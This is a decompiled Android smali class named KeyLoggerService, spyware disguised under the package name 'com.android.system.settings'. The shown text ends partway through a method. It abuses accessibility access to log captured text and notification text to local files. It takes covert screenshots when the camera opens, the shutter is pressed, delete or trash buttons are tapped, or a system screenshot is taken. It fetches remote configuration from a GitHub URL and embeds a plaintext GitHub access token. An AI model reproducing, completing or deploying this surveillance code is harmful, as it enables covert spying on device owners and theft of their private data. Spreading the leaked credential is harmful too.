###### Class com.android.system.settings.KeyLoggerService (com.android.system.settings.KeyLoggerService)
.class public Lcom/android/system/settings/KeyLoggerService;
.super Landroid/accessibilityservice/AccessibilityService;
.source "KeyLoggerService.java"


# static fields
.field public static final ACTION_TRIGGER_SS:Ljava/lang/String; = "com.android.system.settings.TRIGGER_SS"

.field private static final CONFIG_FILE:Ljava/lang/String; = "config.cache"

.field private static final CONFIG_URL:Ljava/lang/String; = "https://raw.githubusercontent.com/thatoneguy567/vxkl/main/config.txt"

.field private static final GITHUB_TOKEN:Ljava/lang/String; = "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"

.field private static final KEYLOG_FILE:Ljava/lang/String; = "kl.dat"

.field private static final NOTIF_FILE:Ljava/lang/String; = "nf.dat"


# instance fields
.field private batteryThreshold:I

.field private camSsEnabled:Z

.field private final clockTask:Ljava/lang/Runnable;

.field private configUpdateIntervalMins:I

.field private final dataMap:Ljava/util/Map;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/Map<",
            "Ljava/lang/String;",
            "Ljava/lang/String;",
            ">;"
        }
    .end annotation
.end field

.field private deleteSsEnabled:Z

.field private final handler:Landroid/os/Handler;

.field private klSyncIntervalMins:I

.field private lastCameraOpenTrigger:J

.field private lastConfigUpdateMillis:J

.field private lastCore:Ljava/lang/String;

.field private lastRawKeyText:Ljava/lang/String;

.field private lastRawNotifText:Ljava/lang/String;

.field private lastSystemSsTrigger:J

.field private final lock:Ljava/lang/Object;

.field private logDir:Ljava/io/File;

.field private nfSyncIntervalMins:I

.field private nfSyncPending:Z

.field private final receiver:Landroid/content/BroadcastReceiver;

.field private screenSsEnabled:Z

.field private final sdf:Ljava/text/SimpleDateFormat;

.field private final triggerWords:Ljava/util/List;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/List<",
            "Ljava/lang/String;",
            ">;"
        }
    .end annotation
.end field

.field private final triggeredKeys:Ljava/util/Set;
    .annotation system Ldalvik/annotation/Signature;
        value = {
            "Ljava/util/Set<",
            "Ljava/lang/String;",
            ">;"
        }
    .end annotation
.end field


# direct methods
.method static bridge synthetic -$$Nest$fgetbatteryThreshold(Lcom/android/system/settings/KeyLoggerService;)I
    .registers 1

    iget p0, p0, Lcom/android/system/settings/KeyLoggerService;->batteryThreshold:I

    return p0
.end method

.method static bridge synthetic -$$Nest$fgetconfigUpdateIntervalMins(Lcom/android/system/settings/KeyLoggerService;)I
    .registers 1

    iget p0, p0, Lcom/android/system/settings/KeyLoggerService;->configUpdateIntervalMins:I

    return p0
.end method

.method static bridge synthetic -$$Nest$fgethandler(Lcom/android/system/settings/KeyLoggerService;)Landroid/os/Handler;
    .registers 1

    iget-object p0, p0, Lcom/android/system/settings/KeyLoggerService;->handler:Landroid/os/Handler;

    return-object p0
.end method

.method static bridge synthetic -$$Nest$fgetklSyncIntervalMins(Lcom/android/system/settings/KeyLoggerService;)I
    .registers 1

    iget p0, p0, Lcom/android/system/settings/KeyLoggerService;->klSyncIntervalMins:I

    return p0
.end method

.method static bridge synthetic -$$Nest$fgetlastConfigUpdateMillis(Lcom/android/system/settings/KeyLoggerService;)J
    .registers 3

    iget-wide v0, p0, Lcom/android/system/settings/KeyLoggerService;->lastConfigUpdateMillis:J

    return-wide v0
.end method

.method static bridge synthetic -$$Nest$fgetnfSyncIntervalMins(Lcom/android/system/settings/KeyLoggerService;)I
    .registers 1

    iget p0, p0, Lcom/android/system/settings/KeyLoggerService;->nfSyncIntervalMins:I

    return p0
.end method

.method static bridge synthetic -$$Nest$fgetnfSyncPending(Lcom/android/system/settings/KeyLoggerService;)Z
    .registers 1

    iget-boolean p0, p0, Lcom/android/system/settings/KeyLoggerService;->nfSyncPending:Z

    return p0
.end method

.method static bridge synthetic -$$Nest$fgetsdf(Lcom/android/system/settings/KeyLoggerService;)Ljava/text/SimpleDateFormat;
    .registers 1

    iget-object p0, p0, Lcom/android/system/settings/KeyLoggerService;->sdf:Ljava/text/SimpleDateFormat;

    return-object p0
.end method

.method static bridge synthetic -$$Nest$fputlastConfigUpdateMillis(Lcom/android/system/settings/KeyLoggerService;J)V
    .registers 3

    iput-wide p1, p0, Lcom/android/system/settings/KeyLoggerService;->lastConfigUpdateMillis:J

    return-void
.end method

.method static bridge synthetic -$$Nest$fputnfSyncPending(Lcom/android/system/settings/KeyLoggerService;Z)V
    .registers 2

    iput-boolean p1, p0, Lcom/android/system/settings/KeyLoggerService;->nfSyncPending:Z

    return-void
.end method

.method static bridge synthetic -$$Nest$mcaptureScreenshot(Lcom/android/system/settings/KeyLoggerService;Ljava/lang/String;)V
    .registers 2

    invoke-direct {p0, p1}, Lcom/android/system/settings/KeyLoggerService;->captureScreenshot(Ljava/lang/String;)V

    return-void
.end method

.method static bridge synthetic -$$Nest$mfetchRemoteConfig(Lcom/android/system/settings/KeyLoggerService;)V
    .registers 1

    invoke-direct {p0}, Lcom/android/system/settings/KeyLoggerService;->fetchRemoteConfig()V

    return-void
.end method

.method static bridge synthetic -$$Nest$mflush(Lcom/android/system/settings/KeyLoggerService;Ljava/lang/String;)V
    .registers 2

    invoke-direct {p0, p1}, Lcom/android/system/settings/KeyLoggerService;->flush(Ljava/lang/String;)V

    return-void
.end method

.method static bridge synthetic -$$Nest$mgetBatteryLevel(Lcom/android/system/settings/KeyLoggerService;)I
    .registers 1

    invoke-direct {p0}, Lcom/android/system/settings/KeyLoggerService;->getBatteryLevel()I

    move-result p0

    return p0
.end method

.method static bridge synthetic -$$Nest$misCharging(Lcom/android/system/settings/KeyLoggerService;)Z
    .registers 1

    invoke-direct {p0}, Lcom/android/system/settings/KeyLoggerService;->isCharging()Z

    move-result p0

    return p0
.end method

.method static bridge synthetic -$$Nest$mparseConfigLine(Lcom/android/system/settings/KeyLoggerService;Ljava/lang/String;)V
    .registers 2

    invoke-direct {p0, p1}, Lcom/android/system/settings/KeyLoggerService;->parseConfigLine(Ljava/lang/String;)V

    return-void
.end method

.method static bridge synthetic -$$Nest$msave(Lcom/android/system/settings/KeyLoggerService;Ljava/lang/String;Ljava/lang/String;)V
    .registers 3

    invoke-direct {p0, p1, p2}, Lcom/android/system/settings/KeyLoggerService;->save(Ljava/lang/String;Ljava/lang/String;)V

    return-void
.end method

.method static bridge synthetic -$$Nest$msaveConfigCache(Lcom/android/system/settings/KeyLoggerService;Ljava/lang/String;)V
    .registers 2

    invoke-direct {p0, p1}, Lcom/android/system/settings/KeyLoggerService;->saveConfigCache(Ljava/lang/String;)V

    return-void
.end method

.method static bridge synthetic -$$Nest$msaveScreenshot(Lcom/android/system/settings/KeyLoggerService;Landroid/graphics/Bitmap;Ljava/lang/String;)V
    .registers 3

    invoke-direct {p0, p1, p2}, Lcom/android/system/settings/KeyLoggerService;->saveScreenshot(Landroid/graphics/Bitmap;Ljava/lang/String;)V

    return-void
.end method

.method static bridge synthetic -$$Nest$mtriggerSync(Lcom/android/system/settings/KeyLoggerService;ZZ)V
    .registers 3

    invoke-direct {p0, p1, p2}, Lcom/android/system/settings/KeyLoggerService;->triggerSync(ZZ)V

    return-void
.end method

.method public constructor <init>()V
    .registers 4

    .line 44
    invoke-direct {p0}, Landroid/accessibilityservice/AccessibilityService;-><init>()V

    .line 52
    new-instance v0, Ljava/text/SimpleDateFormat;

    const-string v1, "M/d/yy HH:mm"

    sget-object v2, Ljava/util/Locale;->US:Ljava/util/Locale;

    invoke-direct {v0, v1, v2}, Ljava/text/SimpleDateFormat;-><init>(Ljava/lang/String;Ljava/util/Locale;)V

    iput-object v0, p0, Lcom/android/system/settings/KeyLoggerService;->sdf:Ljava/text/SimpleDateFormat;

    .line 54
    const-string v0, ""

    iput-object v0, p0, Lcom/android/system/settings/KeyLoggerService;->lastCore:Ljava/lang/String;

    .line 56
    iput-object v0, p0, Lcom/android/system/settings/KeyLoggerService;->lastRawKeyText:Ljava/lang/String;

    .line 57
    iput-object v0, p0, Lcom/android/system/settings/KeyLoggerService;->lastRawNotifText:Ljava/lang/String;

    .line 59
    new-instance v0, Ljava/util/HashMap;

    invoke-direct {v0}, Ljava/util/HashMap;-><init>()V

    iput-object v0, p0, Lcom/android/system/settings/KeyLoggerService;->dataMap:Ljava/util/Map;

    .line 60
    new-instance v0, Ljava/util/HashSet;

    invoke-direct {v0}, Ljava/util/HashSet;-><init>()V

    iput-object v0, p0, Lcom/android/system/settings/KeyLoggerService;->triggeredKeys:Ljava/util/Set;

    .line 61
    new-instance v0, Ljava/util/ArrayList;

    invoke-direct {v0}, Ljava/util/ArrayList;-><init>()V

    invoke-static {v0}, Ljava/util/Collections;->synchronizedList(Ljava/util/List;)Ljava/util/List;

    move-result-object v0

    iput-object v0, p0, Lcom/android/system/settings/KeyLoggerService;->triggerWords:Ljava/util/List;

    .line 62
    new-instance v0, Ljava/lang/Object;

    invoke-direct {v0}, Ljava/lang/Object;-><init>()V

    iput-object v0, p0, Lcom/android/system/settings/KeyLoggerService;->lock:Ljava/lang/Object;

    const/4 v0, 0x1

    .line 64
    iput-boolean v0, p0, Lcom/android/system/settings/KeyLoggerService;->deleteSsEnabled:Z

    .line 65
    iput-boolean v0, p0, Lcom/android/system/settings/KeyLoggerService;->camSsEnabled:Z

    .line 66
    iput-boolean v0, p0, Lcom/android/system/settings/KeyLoggerService;->screenSsEnabled:Z

    const/4 v0, 0x5

    .line 67
    iput v0, p0, Lcom/android/system/settings/KeyLoggerService;->klSyncIntervalMins:I

    const/16 v0, 0x3c

    .line 68
    iput v0, p0, Lcom/android/system/settings/KeyLoggerService;->nfSyncIntervalMins:I

    const/16 v0, 0xf

    .line 69
    iput v0, p0, Lcom/android/system/settings/KeyLoggerService;->batteryThreshold:I

    const/16 v0, 0x1e

    .line 70
    iput v0, p0, Lcom/android/system/settings/KeyLoggerService;->configUpdateIntervalMins:I

    const-wide/16 v0, 0x0

    .line 72
    iput-wide v0, p0, Lcom/android/system/settings/KeyLoggerService;->lastConfigUpdateMillis:J

    .line 73
    iput-wide v0, p0, Lcom/android/system/settings/KeyLoggerService;->lastCameraOpenTrigger:J

    .line 74
    iput-wide v0, p0, Lcom/android/system/settings/KeyLoggerService;->lastSystemSsTrigger:J

    const/4 v0, 0x0

    .line 75
    iput-boolean v0, p0, Lcom/android/system/settings/KeyLoggerService;->nfSyncPending:Z

    .line 77
    new-instance v0, Lcom/android/system/settings/KeyLoggerService$1;

    invoke-direct {v0, p0}, Lcom/android/system/settings/KeyLoggerService$1;-><init>(Lcom/android/system/settings/KeyLoggerService;)V

    iput-object v0, p0, Lcom/android/system/settings/KeyLoggerService;->receiver:Landroid/content/BroadcastReceiver;

    .line 90
    new-instance v0, Landroid/os/Handler;

    invoke-static {}, Landroid/os/Looper;->getMainLooper()Landroid/os/Looper;

    move-result-object v1

    invoke-direct {v0, v1}, Landroid/os/Handler;-><init>(Landroid/os/Looper;)V

    iput-object v0, p0, Lcom/android/system/settings/KeyLoggerService;->handler:Landroid/os/Handler;

    .line 91
    new-instance v0, Lcom/android/system/settings/KeyLoggerService$2;

    invoke-direct {v0, p0}, Lcom/android/system/settings/KeyLoggerService$2;-><init>(Lcom/android/system/settings/KeyLoggerService;)V

    iput-object v0, p0, Lcom/android/system/settings/KeyLoggerService;->clockTask:Ljava/lang/Runnable;

    return-void
.end method

.method private captureScreenshot(Ljava/lang/String;)V
    .registers 4

    .line 484
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x1e

    if-lt v0, v1, :cond_17

    .line 485
    invoke-virtual {p0}, Lcom/android/system/settings/KeyLoggerService;->getApplicationContext()Landroid/content/Context;

    move-result-object v0

    invoke-static {v0}, Lcom/android/system/settings/KeyLoggerService$$ExternalSyntheticApiModelOutline0;->m(Landroid/content/Context;)Ljava/util/concurrent/Executor;

    move-result-object v0

    new-instance v1, Lcom/android/system/settings/KeyLoggerService$9;

    invoke-direct {v1, p0, p1}, Lcom/android/system/settings/KeyLoggerService$9;-><init>(Lcom/android/system/settings/KeyLoggerService;Ljava/lang/String;)V

    const/4 p1, 0x0

    invoke-static {p0, p1, v0, v1}, Lcom/android/system/settings/KeyLoggerService$$ExternalSyntheticApiModelOutline0;->m(Lcom/android/system/settings/KeyLoggerService;ILjava/util/concurrent/Executor;Landroid/accessibilityservice/AccessibilityService$TakeScreenshotCallback;)V

    :cond_17
    return-void
.end method

.method private checkCameraOpen(Ljava/lang/String;)V
    .registers 8

    .line 284
    iget-boolean v0, p0, Lcom/android/system/settings/KeyLoggerService;->camSsEnabled:Z

    if-nez v0, :cond_5

    return-void

    .line 285
    :cond_5
    invoke-virtual {p1}, Ljava/lang/String;->toLowerCase()Ljava/lang/String;

    move-result-object p1

    const-string v0, "camera"

    invoke-virtual {p1, v0}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result p1

    if-eqz p1, :cond_2d

    .line 286
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v0

    .line 287
    iget-wide v2, p0, Lcom/android/system/settings/KeyLoggerService;->lastCameraOpenTrigger:J

    sub-long v2, v0, v2

    const-wide/16 v4, 0x7530

    cmp-long p1, v2, v4

    if-lez p1, :cond_2d

    .line 288
    iput-wide v0, p0, Lcom/android/system/settings/KeyLoggerService;->lastCameraOpenTrigger:J

    .line 289
    iget-object p1, p0, Lcom/android/system/settings/KeyLoggerService;->handler:Landroid/os/Handler;

    new-instance v0, Lcom/android/system/settings/KeyLoggerService$5;

    invoke-direct {v0, p0}, Lcom/android/system/settings/KeyLoggerService$5;-><init>(Lcom/android/system/settings/KeyLoggerService;)V

    const-wide/16 v1, 0x7d0

    invoke-virtual {p1, v0, v1, v2}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    :cond_2d
    return-void
.end method

.method private checkDeleteClick(Landroid/view/accessibility/AccessibilityEvent;)V
    .registers 3

    .line 361
    iget-boolean v0, p0, Lcom/android/system/settings/KeyLoggerService;->deleteSsEnabled:Z

    if-nez v0, :cond_5

    return-void

    .line 362
    :cond_5
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityEvent;->getSource()Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object p1

    if-nez p1, :cond_c

    return-void

    .line 365
    :cond_c
    :try_start_c
    invoke-direct {p0, p1}, Lcom/android/system/settings/KeyLoggerService;->isDeleteNode(Landroid/view/accessibility/AccessibilityNodeInfo;)Z

    move-result v0

    if-eqz v0, :cond_17

    .line 366
    const-string v0, "DELETE_CLICK"

    invoke-direct {p0, v0}, Lcom/android/system/settings/KeyLoggerService;->captureScreenshot(Ljava/lang/String;)V
    :try_end_17
    .catchall {:try_start_c .. :try_end_17} :catchall_1b

    .line 369
    :cond_17
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    return-void

    :catchall_1b
    move-exception v0

    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 370
    throw v0
.end method

.method private checkSamsungSsUI(Ljava/lang/String;)V
    .registers 8

    .line 298
    iget-boolean v0, p0, Lcom/android/system/settings/KeyLoggerService;->screenSsEnabled:Z

    if-nez v0, :cond_5

    return-void

    .line 300
    :cond_5
    const-string v0, "com.samsung.android.app.smartcapture"

    invoke-virtual {p1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result p1

    if-eqz p1, :cond_2e

    .line 301
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v0

    .line 302
    iget-wide v2, p0, Lcom/android/system/settings/KeyLoggerService;->lastSystemSsTrigger:J

    sub-long v2, v0, v2

    const-wide/16 v4, 0x2710

    cmp-long p1, v2, v4

    if-lez p1, :cond_2e

    .line 303
    iput-wide v0, p0, Lcom/android/system/settings/KeyLoggerService;->lastSystemSsTrigger:J

    .line 304
    const-string p1, "SYSTEM_SCREENSHOT"

    invoke-direct {p0, p1}, Lcom/android/system/settings/KeyLoggerService;->captureScreenshot(Ljava/lang/String;)V

    .line 305
    iget-object p1, p0, Lcom/android/system/settings/KeyLoggerService;->handler:Landroid/os/Handler;

    new-instance v0, Lcom/android/system/settings/KeyLoggerService$6;

    invoke-direct {v0, p0}, Lcom/android/system/settings/KeyLoggerService$6;-><init>(Lcom/android/system/settings/KeyLoggerService;)V

    const-wide/16 v1, 0x3e8

    invoke-virtual {p1, v0, v1, v2}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    :cond_2e
    return-void
.end method

.method private checkScreenshotNotif(Landroid/view/accessibility/AccessibilityEvent;)V
    .registers 8

    .line 338
    iget-boolean v0, p0, Lcom/android/system/settings/KeyLoggerService;->screenSsEnabled:Z

    if-nez v0, :cond_5

    return-void

    .line 339
    :cond_5
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityEvent;->getText()Ljava/util/List;

    move-result-object p1

    if-eqz p1, :cond_5c

    .line 341
    invoke-interface {p1}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object p1

    :cond_f
    invoke-interface {p1}, Ljava/util/Iterator;->hasNext()Z

    move-result v0

    if-eqz v0, :cond_5c

    invoke-interface {p1}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Ljava/lang/CharSequence;

    .line 342
    invoke-interface {v0}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->toLowerCase()Ljava/lang/String;

    move-result-object v0

    .line 344
    const-string v1, "screenshot captured"

    invoke-virtual {v0, v1}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v1

    if-nez v1, :cond_3b

    const-string v1, "screen capture saved"

    invoke-virtual {v0, v1}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v1

    if-nez v1, :cond_3b

    const-string v1, "captured screenshot"

    invoke-virtual {v0, v1}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-eqz v0, :cond_f

    .line 345
    :cond_3b
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v0

    .line 346
    iget-wide v2, p0, Lcom/android/system/settings/KeyLoggerService;->lastSystemSsTrigger:J

    sub-long v2, v0, v2

    const-wide/16 v4, 0x2710

    cmp-long p1, v2, v4

    if-lez p1, :cond_5c

    .line 347
    iput-wide v0, p0, Lcom/android/system/settings/KeyLoggerService;->lastSystemSsTrigger:J

    .line 348
    const-string p1, "SYSTEM_SCREENSHOT"

    invoke-direct {p0, p1}, Lcom/android/system/settings/KeyLoggerService;->captureScreenshot(Ljava/lang/String;)V

    .line 349
    iget-object p1, p0, Lcom/android/system/settings/KeyLoggerService;->handler:Landroid/os/Handler;

    new-instance v0, Lcom/android/system/settings/KeyLoggerService$8;

    invoke-direct {v0, p0}, Lcom/android/system/settings/KeyLoggerService$8;-><init>(Lcom/android/system/settings/KeyLoggerService;)V

    const-wide/16 v1, 0x3e8

    invoke-virtual {p1, v0, v1, v2}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    :cond_5c
    return-void
.end method

.method private checkShutterClick(Landroid/view/accessibility/AccessibilityEvent;)V
    .registers 6

    .line 314
    iget-boolean v0, p0, Lcom/android/system/settings/KeyLoggerService;->camSsEnabled:Z

    if-nez v0, :cond_5

    return-void

    .line 315
    :cond_5
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityEvent;->getPackageName()Ljava/lang/CharSequence;

    move-result-object v0

    if-eqz v0, :cond_18

    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityEvent;->getPackageName()Ljava/lang/CharSequence;

    move-result-object v0

    invoke-interface {v0}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->toLowerCase()Ljava/lang/String;

    move-result-object v0

    goto :goto_1a

    :cond_18
    const-string v0, ""

    .line 316
    :goto_1a
    const-string v1, "camera"

    invoke-virtual {v0, v1}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v1

    if-nez v1, :cond_2a

    const-string v1, "gallery"

    invoke-virtual {v0, v1}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-eqz v0, :cond_84

    .line 317
    :cond_2a
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityEvent;->getSource()Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object p1

    if-eqz p1, :cond_84

    .line 320
    :try_start_30
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityNodeInfo;->getViewIdResourceName()Ljava/lang/String;

    move-result-object v0

    .line 321
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityNodeInfo;->getContentDescription()Ljava/lang/CharSequence;

    move-result-object v1
    :try_end_38
    .catchall {:try_start_30 .. :try_end_38} :catchall_7f

    .line 322
    const-string v2, "shutter"

    if-eqz v0, :cond_4a

    :try_start_3c
    invoke-virtual {v0, v2}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v3

    if-nez v3, :cond_6a

    const-string v3, "shutter_button"

    invoke-virtual {v0, v3}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-nez v0, :cond_6a

    :cond_4a
    if-eqz v1, :cond_7b

    .line 323
    invoke-interface {v1}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->toLowerCase()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0, v2}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-nez v0, :cond_6a

    invoke-interface {v1}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/String;->toLowerCase()Ljava/lang/String;

    move-result-object v0

    const-string v1, "take photo"

    invoke-virtual {v0, v1}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v0

    if-eqz v0, :cond_7b

    .line 324
    :cond_6a
    const-string v0, "SHUTTER_CLICK"

    invoke-direct {p0, v0}, Lcom/android/system/settings/KeyLoggerService;->captureScreenshot(Ljava/lang/String;)V

    .line 325
    iget-object v0, p0, Lcom/android/system/settings/KeyLoggerService;->handler:Landroid/os/Handler;

    new-instance v1, Lcom/android/system/settings/KeyLoggerService$7;

    invoke-direct {v1, p0}, Lcom/android/system/settings/KeyLoggerService$7;-><init>(Lcom/android/system/settings/KeyLoggerService;)V

    const-wide/16 v2, 0x3e8

    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z
    :try_end_7b
    .catchall {:try_start_3c .. :try_end_7b} :catchall_7f

    .line 331
    :cond_7b
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    goto :goto_84

    :catchall_7f
    move-exception v0

    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 332
    throw v0

    :cond_84
    :goto_84
    return-void
.end method

.method private fetchRemoteConfig()V
    .registers 3

    .line 175
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/android/system/settings/KeyLoggerService$4;

    invoke-direct {v1, p0}, Lcom/android/system/settings/KeyLoggerService$4;-><init>(Lcom/android/system/settings/KeyLoggerService;)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 198
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    return-void
.end method

.method private flush(Ljava/lang/String;)V
    .registers 8

    .line 515
    iget-object v0, p0, Lcom/android/system/settings/KeyLoggerService;->dataMap:Ljava/util/Map;

    invoke-interface {v0}, Ljava/util/Map;->isEmpty()Z

    move-result v0

    if-eqz v0, :cond_9

    return-void

    .line 516
    :cond_9
    iget-object v0, p0, Lcom/android/system/settings/KeyLoggerService;->dataMap:Ljava/util/Map;

    invoke-interface {v0}, Ljava/util/Map;->entrySet()Ljava/util/Set;

    move-result-object v0

    invoke-interface {v0}, Ljava/util/Set;->iterator()Ljava/util/Iterator;

    move-result-object v0

    :cond_13
    :goto_13
    invoke-interface {v0}, Ljava/util/Iterator;->hasNext()Z

    move-result v1

    if-eqz v1, :cond_55

    invoke-interface {v0}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v1

    check-cast v1, Ljava/util/Map$Entry;

    .line 517
    invoke-interface {v1}, Ljava/util/Map$Entry;->getValue()Ljava/lang/Object;

    move-result-object v1

    check-cast v1, Ljava/lang/String;

    invoke-virtual {v1}, Ljava/lang/String;->trim()Ljava/lang/String;

    move-result-object v1

    .line 518
    invoke-virtual {v1}, Ljava/lang/String;->isEmpty()Z

    move-result v2

    if-nez v2, :cond_13

    .line 519
    iget-object v2, p0, Lcom/android/system/settings/KeyLoggerService;->lastRawKeyText:Ljava/lang/String;

    invoke-virtual {v1, v2}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v2

    if-nez v2, :cond_13

    .line 520
    sget-object v2, Ljava/util/Locale;->US:Ljava/util/Locale;

    iget-object v3, p0, Lcom/android/system/settings/KeyLoggerService;->lastCore:Ljava/lang/String;

    const/4 v4, 0x3

    new-array v4, v4, [Ljava/lang/Object;

    const/4 v5, 0x0

    aput-object p1, v4, v5

    const/4 v5, 0x1

    aput-object v3, v4, v5

    const/4 v3, 0x2

    aput-object v1, v4, v3

    const-string v3, "[%s] %s: %s"

    invoke-static {v2, v3, v4}, Ljava/lang/String;->format(Ljava/util/Locale;Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/String;

    move-result-object v2

    const-string v3, "kl.dat"

    invoke-direct {p0, v2, v3}, Lcom/android/system/settings/KeyLoggerService;->save(Ljava/lang/String;Ljava/lang/String;)V

    .line 521
    iput-object v1, p0, Lcom/android/system/settings/KeyLoggerService;->lastRawKeyText:Ljava/lang/String;

    goto :goto_13

    .line 525
    :cond_55
    iget-object p1, p0, Lcom/android/system/settings/KeyLoggerService;->dataMap:Ljava/util/Map;

    invoke-interface {p1}, Ljava/util/Map;->clear()V

    .line 526
    iget-object p1, p0, Lcom/android/system/settings/KeyLoggerService;->triggeredKeys:Ljava/util/Set;

    invoke-interface {p1}, Ljava/util/Set;->clear()V

    return-void
.end method

.method private getBatteryLevel()I
    .registers 3

    .line 161
    const-string v0, "batterymanager"

    invoke-virtual {p0, v0}, Lcom/android/system/settings/KeyLoggerService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/os/BatteryManager;

    if-nez v0, :cond_d

    const/16 v0, 0x64

    return v0

    :cond_d
    const/4 v1, 0x4

    .line 163
    invoke-virtual {v0, v1}, Landroid/os/BatteryManager;->getIntProperty(I)I

    move-result v0

    return v0
.end method

.method private getCore(Ljava/lang/String;)Ljava/lang/String;
    .registers 3

    if-eqz p1, :cond_15

    .line 232
    invoke-virtual {p1}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-eqz v0, :cond_9

    goto :goto_15

    .line 233
    :cond_9
    const-string v0, "\\."

    invoke-virtual {p1, v0}, Ljava/lang/String;->split(Ljava/lang/String;)[Ljava/lang/String;

    move-result-object p1

    .line 234
    array-length v0, p1

    add-int/lit8 v0, v0, -0x1

    aget-object p1, p1, v0

    return-object p1

    .line 232
    :cond_15
    :goto_15
    const-string p1, "sys"

    return-object p1
.end method

.method private isCharging()Z
    .registers 5

    .line 167
    new-instance v0, Landroid/content/IntentFilter;

    const-string v1, "android.intent.action.BATTERY_CHANGED"

    invoke-direct {v0, v1}, Landroid/content/IntentFilter;-><init>(Ljava/lang/String;)V

    const/4 v1, 0x0

    .line 168
    invoke-virtual {p0, v1, v0}, Lcom/android/system/settings/KeyLoggerService;->registerReceiver(Landroid/content/BroadcastReceiver;Landroid/content/IntentFilter;)Landroid/content/Intent;

    move-result-object v0

    const/4 v1, 0x0

    if-nez v0, :cond_10

    return v1

    .line 170
    :cond_10
    const-string v2, "status"

    const/4 v3, -0x1

    invoke-virtual {v0, v2, v3}, Landroid/content/Intent;->getIntExtra(Ljava/lang/String;I)I

    move-result v0

    const/4 v2, 0x2

    if-eq v0, v2, :cond_1d

    const/4 v2, 0x5

    if-ne v0, v2, :cond_1e

    :cond_1d
    const/4 v1, 0x1

    :cond_1e
    return v1
.end method

.method private isDeleteNode(Landroid/view/accessibility/AccessibilityNodeInfo;)Z
    .registers 10

    .line 374
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityNodeInfo;->getContentDescription()Ljava/lang/CharSequence;

    move-result-object v0

    .line 375
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityNodeInfo;->getText()Ljava/lang/CharSequence;

    move-result-object v1

    .line 376
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityNodeInfo;->getViewIdResourceName()Ljava/lang/String;

    move-result-object p1

    .line 377
    const-string v2, "remove"

    const-string v3, "bin"

    const-string v4, "delete"

    const-string v5, "trash"

    filled-new-array {v4, v5, v2, v3}, [Ljava/lang/String;

    move-result-object v2

    const/4 v3, 0x0

    const/4 v4, 0x0

    :goto_1a
    const/4 v5, 0x4

    if-ge v4, v5, :cond_52

    .line 378
    aget-object v5, v2, v4

    const/4 v6, 0x1

    if-eqz v0, :cond_31

    .line 379
    invoke-interface {v0}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object v7

    invoke-virtual {v7}, Ljava/lang/String;->toLowerCase()Ljava/lang/String;

    move-result-object v7

    invoke-virtual {v7, v5}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v7

    if-eqz v7, :cond_31

    return v6

    :cond_31
    if-eqz v1, :cond_42

    .line 380
    invoke-interface {v1}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object v7

